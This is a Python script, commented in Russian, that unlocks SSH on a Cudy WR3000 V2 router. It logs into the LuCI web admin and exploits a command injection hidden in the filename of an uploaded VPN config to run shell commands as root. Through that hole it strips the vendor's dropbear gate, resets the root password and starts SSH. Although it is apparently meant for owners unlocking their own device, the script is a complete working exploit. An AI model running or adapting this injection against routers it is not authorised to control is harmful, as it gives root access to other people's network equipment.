#!/usr/bin/env python3
"""
Включение SSH (dropbear) на Cudy WR3000 V2 по заводской прошивке после сброса.

Скрипт НЕ перезагружает роутер и не трогает Tachyon/интернет.
Работает через веб-интерфейс LuCI (RCE через VPN client config), затем:
  - делает бэкап /etc/init.d/dropbear;
  - убирает заводскую проверку bdinfo dbg;
  - задаёт root-пароль;
  - включает и запускает dropbear;
  - проверяет порт 22.

Использование:
  python3 enable_cudy_ssh.py \
    --password 'ПАРОЛЬ_ВЕБ_АДМИНКИ' \
    --root-password 'НОВЫЙ_ROOT_ПАРОЛЬ'

Если --root-password не указан, скрипт сгенерирует временный пароль и напечатает его.

Требования:
  - компьютер в LAN/Wi-Fi роутера;
  - установлен пакет requests (python3 -m pip install requests);
  - не запускать, если вы уже подключены к роутеру по SSH: скрипт перезапускает dropbear.
"""

import argparse
import hashlib
import html
import re
import secrets
import string
import sys
import time
import uuid

try:
    import requests
except ImportError:
    print("[-] Нет модуля requests. Установите: python3 -m pip install requests", file=sys.stderr)
    raise SystemExit(1)

BASE = "http://192.168.10.1"
SAFE_ROOT_PASSWORD_RE = re.compile(r"^[A-Za-z0-9._-]{8,}$")


class Cudy:
    def __init__(self, base, username, password):
        self.base = base.rstrip("/")
        self.username = username
        self.password = password
        self.s = requests.Session()
        self.s.headers.update({"User-Agent": "cudy-enable-ssh/1.0"})

    def _login(self):
        r = self.s.get(self.base + "/cgi-bin/luci/", timeout=10)
        r.raise_for_status()
        vals = {}
        for m in re.finditer(r"<input[^>]*>", r.text):
            tag = m.group(0)
            nm = re.search(r'name=["\']([^"\']+)["\']', tag)
            val = re.search(r'value=["\']([^"\']*)["\']', tag)
            if nm:
                vals[html.unescape(nm.group(1))] = html.unescape(val.group(1)) if val else ""

        salt = vals.get("salt", "")
        token = vals.get("token", "")
        h = hashlib.sha256((self.password + salt).encode()).hexdigest()
        h = hashlib.sha256((h + token).encode()).hexdigest()

        data = dict(vals)
        data.update({
            "luci_username": self.username,
            "luci_password": h,
            "luci_language": "en",
        })
        r = self.s.post(self.base + "/cgi-bin/luci/", data=data, timeout=10)
        if r.status_code not in (200, 302):
            raise RuntimeError(f"LuCI login failed: HTTP {r.status_code}")

    def _find_vpn_section(self):
        # На WR3000 V2 после сброса это обычно cfg026184.
        try:
            r = self.s.get(self.base + "/cgi-bin/luci/admin/network/vpn/client", timeout=10)
            ids = re.findall(r"/vpn/client/config/([A-Za-z0-9_]+)", r.text)
            if ids:
                return ids[0]
        except Exception:
            pass
        return "cfg026184"

    def _run(self, command, tag):
        out = "cudy_ssh_" + tag + ".txt"
        path = f"{self.base}/cgi-bin/luci/admin/network/vpn/client/config/{self.vpn_section}"
        g = self.s.get(path, timeout=10)
        if g.status_code != 200 or "token" not in g.text:
            raise RuntimeError(f"VPN page unavailable: HTTP {g.status_code}")

        m = re.search(r'name=["\']token["\']\s+value=["\']([^"\']+)', g.text)
        if not m:
            raise RuntimeError("Could not find LuCI token on VPN page")
        token = m.group(1)
        s = self.vpn_section

        fields = [
            ("token", token),
            ("timeclock", ""),
            ("cbi.submit", "1"),
            (f"cbid.vpn.{s}.description", "testtmp"),
            (f"cbid.vpn.{s}.proto", "openvpn"),
            (f"cbid.vpn.{s}.filter", "allow"),
            (f"cbid.vpn.{s}.policy", "none"),
            (f"cbid.vpn.{s}.rule", "allow"),
            (f"cbid.vpn.{s}.s2s", "0"),
            (f"cbi.cbe.vpn.{s}.s2s", "1"),
            (f"cbid.vpn.{s}.ovpn.upload", "true"),
        ]

        # Команда выполняется в filenames через shell-инъекцию в Cudy UI.
        # Внутри команды не используем одинарные/двойные кавычки и $.
        fname = "$( (" + command + ") > /www/" + out + " 2>&1 ).txt"
        files = [(f"cbid.vpn.{s}.ovpn", (fname, b"X\n", "application/octet-stream"))]

        r = self.s.post(path, data=fields, files=files, timeout=20)
        if r.status_code not in (200, 502):
            raise RuntimeError(f"Command upload failed: HTTP {r.status_code}")

        deadline = time.time() + 20
        content = ""
        while time.time() < deadline:
            res = self.s.get(self.base + "/" + out, timeout=10)
            content = res.content.decode("utf-8", "replace")
            if "===DONE" in content:
                return content.replace("===DONE", "").strip()
            time.sleep(0.4)
        raise RuntimeError("Command did not finish; last output: " + content[:500])

    def setup(self, root_password):
        self._login()
        self.vpn_section = self._find_vpn_section()
        tag = uuid.uuid4().hex[:10]

        print(f"[*] LuCI login OK, VPN section: {self.vpn_section}")

        out = self._run("id; uname -a; cut -d. -f1 /proc/uptime; echo ===DONE", tag + "a")
        print("[*] Root check:")
        print(out)
        if "uid=0(root)" not in out:
            raise RuntimeError("RCE did not execute as root; stopping")

        # 1. Бэкап init-скрипта (только если его ещё нет).
        self._run(
            "test -f /etc/init.d/dropbear.cudybak || "
            "cp /etc/init.d/dropbear /etc/init.d/dropbear.cudybak; "
            "ls -l /etc/init.d/dropbear.cudybak; echo ===DONE",
            tag + "b",
        )

        # 2. Убрать заводскую проверку bdinfo dbg.
        self._run(
            "sed -i /bdinfo/d /etc/init.d/dropbear; "
            "grep -n bdinfo /etc/init.d/dropbear || echo GATE_REMOVED; echo ===DONE",
            tag + "c",
        )

        # 3. Задать root-пароль (только безопасные символы).
        self._run(
            "yes " + root_password + " | passwd root 2>&1; "
            "echo ROOT_PASSWORD_SET; echo ===DONE",
            tag + "d",
        )

        # 4. Включить автозапуск и запустить dropbear.
        # killall нужен, только если до этого был вручную запущен временный dropbear.
        out = self._run(
            "/etc/init.d/dropbear enable 2>&1; "
            "killall dropbear 2>/dev/null; sleep 1; "
            "/etc/init.d/dropbear start 2>&1; sleep 2; "
            "echo ===STATUS; /etc/init.d/dropbear status 2>&1; "
            "echo ===PORT; netstat -lnt 2>/dev/null | grep :22 || echo PORT22_CLOSED; "
            "echo ===RCD; ls -l /etc/rc.d/S22dropbear 2>&1; "
            "echo ===KEYS; ls -l /etc/dropbear; "
            "echo ===DONE",
            tag + "e",
        )
        print("[*] Dropbear setup:")
        print(out)

        if "PORT22_CLOSED" in out:
            raise RuntimeError("Port 22 is not listening after setup")
        if "S22dropbear" not in out:
            raise RuntimeError("Dropbear autostart symlink was not created")

        return out


def main():
    p = argparse.ArgumentParser(description="Enable SSH on Cudy WR3000 V2 without reboot")
    p.add_argument("--base", default=BASE, help="router base URL (default: http://192.168.10.1)")
    p.add_argument("--user", default="admin", help="LuCI username (default: admin)")
    p.add_argument("--password", required=True, help="LuCI web admin password")
    p.add_argument("--root-password", help="new root password (A-Z a-z 0-9 . _ -, min 8 chars)")
    args = p.parse_args()

    root_password = args.root_password
    if not root_password:
        alphabet = string.ascii_letters + string.digits
        root_password = "CudySsh-" + "".join(secrets.choice(alphabet) for _ in range(12))

    if not SAFE_ROOT_PASSWORD_RE.match(root_password):
        print(
            "[-] root-password должен быть не короче 8 символов и содержать только "
            "A-Z a-z 0-9 . _ - (иначе сломается shell-инъекция).\n"
            "    После входа по SSH смените его командой: passwd root",
            file=sys.stderr,
        )
        raise SystemExit(2)

    base = args.base.rstrip("/")
    print(f"[*] Router: {base}")

    try:
        c = Cudy(base, args.user, args.password)
        c.setup(root_password)
    except Exception as exc:
        print(f"[-] Ошибка: {exc}", file=sys.stderr)
        print(f"[!] Если пароль root уже успел измениться, он равен: {root_password}", file=sys.stderr)
        raise SystemExit(1)

    host = base.split("://", 1)[-1].rstrip("/")
    print()
    print("[+] SSH включён без перезагрузки роутера.")
    print(f"[+] Root password: {root_password}")
    print("[+] Проверка:")
    print(f"    sshpass -p '{root_password}' ssh -B wlan0 -o StrictHostKeyChecking=no "
          f"-o UserKnownHostsFile=/dev/null root@{host}")
    print("[!] Сразу смените пароль после входа: passwd root")


if __name__ == "__main__":
    main()
